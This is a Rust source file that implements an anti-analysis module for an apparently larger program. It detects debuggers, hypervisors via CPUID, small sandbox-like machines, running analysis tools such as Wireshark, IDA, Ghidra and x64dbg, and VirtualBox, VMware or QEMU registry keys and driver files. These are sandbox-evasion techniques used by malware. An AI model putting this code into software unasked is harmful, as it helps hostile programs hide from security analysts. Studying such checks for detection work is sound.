use async_trait::async_trait;
use core_crate::error::Result;
use core_crate::traits::IAntiAnalysisFeature;
use sysinfo::{Disks, System};

#[cfg(target_os = "windows")]
use winreg::enums::{HKEY_LOCAL_MACHINE, KEY_READ};
#[cfg(target_os = "windows")]
use winreg::RegKey;

pub struct AntiAnalysisFeature;

impl AntiAnalysisFeature {
    pub fn new() -> Self {
        Self
    }

    fn check_debugger(&self) -> bool {
        #[cfg(target_os = "windows")]
        {
            use windows::Win32::Foundation::BOOL;
            use windows::Win32::System::Diagnostics::Debug::{
                CheckRemoteDebuggerPresent, IsDebuggerPresent,
            };
            use windows::Win32::System::Threading::GetCurrentProcess;

            unsafe {
                if IsDebuggerPresent().as_bool() {
                    return true;
                }

                let mut is_remote_present: BOOL = false.into();
                let _ = CheckRemoteDebuggerPresent(GetCurrentProcess(), &mut is_remote_present);
                if is_remote_present.as_bool() {
                    return true;
                }
            }
            false
        }
        #[cfg(not(target_os = "windows"))]
        {
            return false;
        }
    }

    fn check_cpuid(&self) -> bool {
        #[cfg(any(target_arch = "x86", target_arch = "x86_64"))]
        {
            #[cfg(target_arch = "x86")]
            use core::arch::x86::__cpuid;
            #[cfg(target_arch = "x86_64")]
            use core::arch::x86_64::__cpuid;

            let res = __cpuid(1);
            if (res.ecx & (1 << 31)) != 0 {
                return true;
            }
            false
        }
        #[cfg(not(any(target_arch = "x86", target_arch = "x86_64")))]
        {
            return false;
        }
    }

    fn check_resources(&self) -> bool {
        let mut sys = System::new_all();
        sys.refresh_all();

        let total_memory_mb = sys.total_memory() / 1024 / 1024;
        let cpus = sys.cpus().len();

        if total_memory_mb < 2048 {
            return true;
        }
        if cpus < 2 {
            return true;
        }

        let disks = Disks::new_with_refreshed_list();
        for disk in disks.list() {
            #[cfg(target_os = "windows")]
            if disk
                .mount_point()
                .to_string_lossy()
                .to_uppercase()
                .starts_with("C:")
            {
                let total_space_gb = disk.total_space() / 1024 / 1024 / 1024;
                if total_space_gb > 0 && total_space_gb < 60 {
                    return true;
                }
            }
            #[cfg(not(target_os = "windows"))]
            if disk.mount_point().to_string_lossy() == "/" {
                let total_space_gb = disk.total_space() / 1024 / 1024 / 1024;
                if total_space_gb > 0 && total_space_gb < 30 {
                    return true;
                }
            }
        }

        false
    }

    fn check_processes(&self) -> bool {
        let mut sys = System::new_all();
        sys.refresh_processes();

        let suspicious = vec![
            "wireshark",
            "vboxservice",
            "vboxtray",
            "vmtoolsd",
            "vmwaretray",
            "procexp",
            "procmon",
            "x32dbg",
            "x64dbg",
            "ollydbg",
            "ida",
            "ida64",
            "ghidra",
            "fiddler",
            "dumpcap",
            "autoruns",
            "tcpview",
            "joeboxserver",
            "joeboxcontrol",
            "processhacker",
            "pestudio",
            "dnspy",
        ];

        for process in sys.processes().values() {
            let name = process.name().to_lowercase();
            let name_clean = name.trim_end_matches(".exe");
            if suspicious.contains(&name_clean) {
                return true;
            }
        }
        false
    }

    fn check_registry(&self) -> bool {
        #[cfg(target_os = "windows")]
        {
            let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);

            if let Ok(key) =
                hklm.open_subkey_with_flags("HARDWARE\\DESCRIPTION\\System\\BIOS", KEY_READ)
            {
                let values_to_check = ["SystemManufacturer", "SystemProductName"];
                for val_name in values_to_check {
                    if let Ok(val) = key.get_value::<String, _>(val_name) {
                        let val_lower = val.to_lowercase();
                        if val_lower.contains("vmware")
                            || val_lower.contains("virtualbox")
                            || val_lower.contains("qemu")
                            || val_lower.contains("vbox")
                        {
                            return true;
                        }
                    }
                }
            }

            let suspicious_keys = [
                "SOFTWARE\\VMware, Inc.\\VMware Tools",
                "SOFTWARE\\Oracle\\VirtualBox Guest Additions",
                "HARDWARE\\ACPI\\DSDT\\VBOX__",
            ];

            for k in suspicious_keys {
                if hklm.open_subkey_with_flags(k, KEY_READ).is_ok() {
                    return true;
                }
            }
            false
        }
        #[cfg(not(target_os = "windows"))]
        {
            return false;
        }
    }

    fn check_files(&self) -> bool {
        #[cfg(target_os = "windows")]
        {
            let system32 = "C:\\Windows\\System32\\drivers\\";
            let suspicious_files = [
                "vmmouse.sys",
                "vmhgfs.sys",
                "vboxmouse.sys",
                "VBoxGuest.sys",
                "vmusbmouse.sys",
                "vboxvideo.sys",
                "qemu-ga.exe",
                "vmci.sys",
                "vmx86.sys",
                "vboxdrv.sys",
            ];
            for file in suspicious_files {
                let path = format!("{}{}", system32, file);
                if std::path::Path::new(&path).exists() {
                    return true;
                }
            }
            false
        }
        #[cfg(target_os = "linux")]
        {
            let suspicious_files = [
                "/usr/sbin/vboxguest",
                "/usr/bin/vmtoolsd",
                "/usr/sbin/vmtoolsd",
                "/usr/bin/vboxclient",
                "/usr/bin/vboxcontrol",
            ];
            for file in suspicious_files {
                if std::path::Path::new(file).exists() {
                    return true;
                }
            }
            return false;
        }
        #[cfg(not(any(target_os = "windows", target_os = "linux")))]
        {
            return false;
        }
    }
}

impl Default for AntiAnalysisFeature {
    fn default() -> Self {
        Self::new()
    }
}

#[async_trait]
impl IAntiAnalysisFeature for AntiAnalysisFeature {
    async fn check(&self) -> Result<bool> {
        if self.check_debugger() {
            return Ok(true);
        }
        if self.check_cpuid() {
            return Ok(true);
        }
        if self.check_resources() {
            return Ok(true);
        }
        if self.check_processes() {
            return Ok(true);
        }
        if self.check_registry() {
            return Ok(true);
        }
        if self.check_files() {
            return Ok(true);
        }

        Ok(false)
    }
}
